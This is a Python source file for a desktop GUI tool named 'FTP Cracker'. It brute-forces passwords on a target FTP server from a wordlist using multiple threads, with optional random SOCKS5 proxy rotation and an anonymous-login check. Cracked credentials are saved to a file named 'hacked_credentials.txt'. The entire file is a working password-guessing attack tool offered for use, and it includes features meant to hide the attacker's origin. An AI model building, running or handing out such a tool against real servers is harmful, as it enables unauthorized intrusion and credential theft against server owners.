import tkinter as tk
from tkinter import scrolledtext, messagebox, filedialog
import ftplib
import threading
import concurrent.futures
import socket
import socks  # pip3 install pysocks
import random
import csv
import datetime

# --- Configuration ---
PROXY_LIST_FILE = "proxies.txt"
CREDENTIALS_FILE = "hacked_credentials.txt"
AUDIT_LOG_FILE = "ftp_audit_log.csv"
THREADS = 10

# --- Color Palette (Dark Mode) ---
COLOR_BG = "#1e1e1e"        # Dark Background
COLOR_PANEL = "#252526"     # Slightly Lighter Panels
COLOR_TEXT = "#d4d4d4"      # Light Grey Text
COLOR_ACCENT = "#007acc"    # VS Code Blue
COLOR_SUCCESS = "#4caf50"   # Green
COLOR_FAIL = "#f44336"      # Red
COLOR_TERMINAL = "#000000"  # Black for logs

class FTPCrackerDark:
    def __init__(self, root):
        self.root = root
        self.root.title("FTP Cracker @yashdhoble")
        self.root.geometry("750x650")
        self.root.configure(bg=COLOR_BG)
        
        # State Variables
        self.found_flag = False
        self.is_running = False
        self.stats = {"total": 0, "success": 0, "fail": 0}
        
        # Checkbox Variable
        self.use_proxy_var = tk.BooleanVar(value=False) 

        self.init_csv_log()

        # --- Custom Styles ---
        self.header_font = ("Helvetica", 14, "bold")
        self.label_font = ("Segoe UI", 10)
        self.entry_bg = "#3c3c3c"
        
        self.create_ui()

    def create_ui(self):
        # 1. HEADER
        header_frame = tk.Frame(self.root, bg=COLOR_PANEL, height=50)
        header_frame.pack(fill="x")
        tk.Label(header_frame, text="FTP Cracker", font=("Impact", 18), 
                 bg=COLOR_PANEL, fg=COLOR_ACCENT).pack(pady=10)

        # 2. CONFIGURATION PANEL
        config_frame = tk.Frame(self.root, bg=COLOR_BG, pady=20)
        config_frame.pack(fill="x", padx=20)

        # Grid Layout for Inputs
        tk.Label(config_frame, text="TARGET IP:", font=self.label_font, bg=COLOR_BG, fg=COLOR_TEXT).grid(row=0, column=0, sticky="e", padx=10)
        self.entry_ip = tk.Entry(config_frame, width=35, bg=self.entry_bg, fg="white", insertbackground="white", relief="flat", font=("Consolas", 11))
        self.entry_ip.grid(row=0, column=1, pady=5)

        tk.Label(config_frame, text="USERNAME:", font=self.label_font, bg=COLOR_BG, fg=COLOR_TEXT).grid(row=1, column=0, sticky="e", padx=10)
        self.entry_user = tk.Entry(config_frame, width=35, bg=self.entry_bg, fg="white", insertbackground="white", relief="flat", font=("Consolas", 11))
        self.entry_user.grid(row=1, column=1, pady=5)

        tk.Label(config_frame, text="WORDLIST:", font=self.label_font, bg=COLOR_BG, fg=COLOR_TEXT).grid(row=2, column=0, sticky="e", padx=10)
        self.entry_wordlist = tk.Entry(config_frame, width=35, bg=self.entry_bg, fg="white", insertbackground="white", relief="flat", font=("Consolas", 11))
        self.entry_wordlist.insert(0, "wordlist.txt")
        self.entry_wordlist.grid(row=2, column=1, pady=5)
        
        tk.Button(config_frame, text="BROWSE", command=self.browse_file, bg=COLOR_PANEL, fg="white", 
                  activebackground=COLOR_ACCENT, borderwidth=0, font=("Arial", 8)).grid(row=2, column=2, padx=5)

        # --- NEW: PROXY CHECKBOX ---
        tk.Checkbutton(config_frame, text="Enable Proxy Rotation", variable=self.use_proxy_var,
                       bg=COLOR_BG, fg="orange", selectcolor=COLOR_PANEL, activebackground=COLOR_BG, 
                       activeforeground="orange", font=("Segoe UI", 9)).grid(row=3, column=1, sticky="w", pady=(5,0))

        # 3. STATS DASHBOARD
        stats_frame = tk.Frame(self.root, bg=COLOR_BG)
        stats_frame.pack(fill="x", padx=20, pady=10)
        
        def create_card(parent, label, color):
            f = tk.Frame(parent, bg=COLOR_PANEL, padx=20, pady=10)
            f.pack(side=tk.LEFT, expand=True, fill="x", padx=5)
            tk.Label(f, text=label, font=("Arial", 9), bg=COLOR_PANEL, fg="gray").pack()
            lbl_val = tk.Label(f, text="0", font=("Impact", 20), bg=COLOR_PANEL, fg=color)
            lbl_val.pack()
            return lbl_val

        self.lbl_total = create_card(stats_frame, "ATTEMPTS", "white")
        self.lbl_fail = create_card(stats_frame, "FAILED", COLOR_FAIL)
        self.lbl_success = create_card(stats_frame, "CRACKED", COLOR_SUCCESS)

        # 4. ACTION BUTTONS
        btn_frame = tk.Frame(self.root, bg=COLOR_BG)
        btn_frame.pack(pady=15)

        self.btn_anon = tk.Button(btn_frame, text="CHECK ANONYMOUS", command=self.check_anonymous, 
                                  bg="#333", fg="cyan", font=("Arial", 10, "bold"), width=20, pady=5, borderwidth=0)
        self.btn_anon.pack(side=tk.LEFT, padx=10)

        self.btn_start = tk.Button(btn_frame, text="INITIATE ATTACK", command=self.start_thread, 
                                   bg=COLOR_ACCENT, fg="white", font=("Arial", 10, "bold"), width=20, pady=5, borderwidth=0)
        self.btn_start.pack(side=tk.LEFT, padx=10)

        # 5. TERMINAL LOG
        tk.Label(self.root, text=" SYSTEM LOGS >_", font=("Consolas", 10), bg=COLOR_BG, fg="gray").pack(anchor="w", padx=25)
        self.log_area = scrolledtext.ScrolledText(self.root, width=80, height=12, bg=COLOR_TERMINAL, fg="#33ff00", 
                                                  font=("Consolas", 10), borderwidth=0, state='disabled')
        self.log_area.pack(padx=20, pady=5, fill="both", expand=True)
        
        self.log_area.tag_config('success', foreground='#00ff00')
        self.log_area.tag_config('failure', foreground='#ff3333')
        self.log_area.tag_config('info', foreground='cyan')
        self.log_area.tag_config('warning', foreground='orange')

    # --- LOGIC HANDLERS ---

    def init_csv_log(self):
        try:
            with open(AUDIT_LOG_FILE, "a", newline='') as f: pass
            with open(AUDIT_LOG_FILE, "r") as f: content = f.read()
            if not content:
                with open(AUDIT_LOG_FILE, "w", newline='') as f:
                    writer = csv.writer(f)
                    writer.writerow(["Timestamp", "Target IP", "Username", "Password", "Status", "Details"])
        except Exception: pass

    def log_to_csv(self, host, user, pwd, status, details):
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            with open(AUDIT_LOG_FILE, "a", newline='') as f:
                writer = csv.writer(f)
                writer.writerow([timestamp, host, user, pwd, status, details])
        except Exception: pass

    def update_stats_ui(self):
        self.lbl_total.config(text=str(self.stats['total']))
        self.lbl_fail.config(text=str(self.stats['fail']))
        self.lbl_success.config(text=str(self.stats['success']))

    def log_gui(self, message, tag=None):
        self.log_area.config(state='normal')
        self.log_area.insert(tk.END, f"[{datetime.datetime.now().strftime('%H:%M:%S')}] {message}\n", tag)
        self.log_area.see(tk.END)
        self.log_area.config(state='disabled')

    def browse_file(self):
        filename = filedialog.askopenfilename()
        if filename:
            self.entry_wordlist.delete(0, tk.END)
            self.entry_wordlist.insert(0, filename)

    def get_random_proxy(self):
        try:
            with open(PROXY_LIST_FILE, "r") as f:
                proxies = f.read().splitlines()
                if not proxies: return None
                proxy = random.choice(proxies)
                ip, port = proxy.split(":")
                return (ip, int(port))
        except FileNotFoundError:
            return None

    def check_anonymous(self):
        host = self.entry_ip.get().strip()
        if not host:
            messagebox.showerror("Error", "Please enter IP")
            return
        
        self.log_gui(f"Checking Anonymous Login on {host}...", 'info')
        
        def run():
            try:
                s = ftplib.FTP()
                s.connect(host, 21, timeout=5)
                s.login("anonymous", "anonymous")
                self.log_gui(f"ANONYMOUS ACCESS GRANTED: {host}", 'success')
                self.log_to_csv(host, "anonymous", "anonymous", "SUCCESS", "Anonymous Access Allowed")
                s.quit()
                messagebox.showinfo("Alert", "Anonymous Login is ENABLED!")
            except Exception as e:
                self.log_gui(f"Anonymous login disabled.", 'failure')
                self.log_to_csv(host, "anonymous", "anonymous", "FAIL", str(e))

        threading.Thread(target=run, daemon=True).start()

    def attack_logic(self, host, user, wordlist):
        try:
            with open(wordlist, "r", errors="ignore") as f:
                passwords = f.read().splitlines()
        except FileNotFoundError:
            self.log_gui(f"Wordlist file not found!", 'failure')
            self.btn_start.config(state='normal')
            return

        proxy_enabled = self.use_proxy_var.get()
        self.log_gui(f"Loaded {len(passwords)} passwords. Proxy Mode: {'ON' if proxy_enabled else 'OFF'}", 'info')
        
        def attempt(password):
            if self.found_flag or not self.is_running: return

            # --- UPDATED PROXY LOGIC ---
            # Only use proxy if Checkbox is TRUE AND proxy file exists
            if self.use_proxy_var.get():
                proxy = self.get_random_proxy()
                if proxy:
                    socks.setdefaultproxy(socks.PROXY_TYPE_SOCKS5, proxy[0], proxy[1])
                    socket.socket = socks.socksocket
                else:
                    # Fallback if checkbox is checked but no proxies found
                    self.log_gui("Proxy enabled but no proxies found! Connecting directly...", 'warning')
                    socket.socket = socket._socketobject if hasattr(socket, "_socketobject") else socket.socket
            else:
                # Force direct connection
                socket.socket = socket._socketobject if hasattr(socket, "_socketobject") else socket.socket

            self.stats["total"] += 1
            self.root.after(0, self.update_stats_ui)

            try:
                server = ftplib.FTP()
                server.connect(host, 21, timeout=5)
                server.login(user, password)
                
                # SUCCESS
                self.stats["success"] += 1
                self.log_gui(f"ACCESS GRANTED: {user}:{password}", 'success')
                self.log_to_csv(host, user, password, "SUCCESS", "Login Successful")
                
                with open(CREDENTIALS_FILE, "a") as f:
                    f.write(f"{host}|{user}|{password}\n")
                
                self.found_flag = True
                self.is_running = False
                self.root.after(0, lambda: messagebox.showinfo("SYSTEM BREACHED", f"Password Found: {password}"))
                server.quit()
                
            except ftplib.error_perm:
                self.stats["fail"] += 1
                self.log_to_csv(host, user, password, "FAIL", "Auth Error (530)")
            except Exception as e:
                self.stats["fail"] += 1
                self.log_to_csv(host, user, password, "ERROR", str(e))
            
            self.root.after(0, self.update_stats_ui)

        with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as executor:
            futures = {executor.submit(attempt, pwd): pwd for pwd in passwords}
            for future in concurrent.futures.as_completed(futures):
                if self.found_flag or not self.is_running:
                    break
        
        self.is_running = False
        self.btn_start.config(state='normal')
        self.log_gui("Operation Finished.", 'info')

    def start_thread(self):
        if self.is_running: return
        
        host = self.entry_ip.get().strip()
        user = self.entry_user.get().strip()
        wordlist = self.entry_wordlist.get().strip()

        if not host or not user or not wordlist:
            messagebox.showerror("Error", "Missing Target Configuration")
            return

        self.found_flag = False
        self.is_running = True
        self.stats = {"total": 0, "success": 0, "fail": 0}
        self.update_stats_ui()
        self.btn_start.config(state='disabled')
        
        threading.Thread(target=self.attack_logic, args=(host, user, wordlist), daemon=True).start()

if __name__ == "__main__":
    root = tk.Tk()
    app = FTPCrackerDark(root)
    root.mainloop()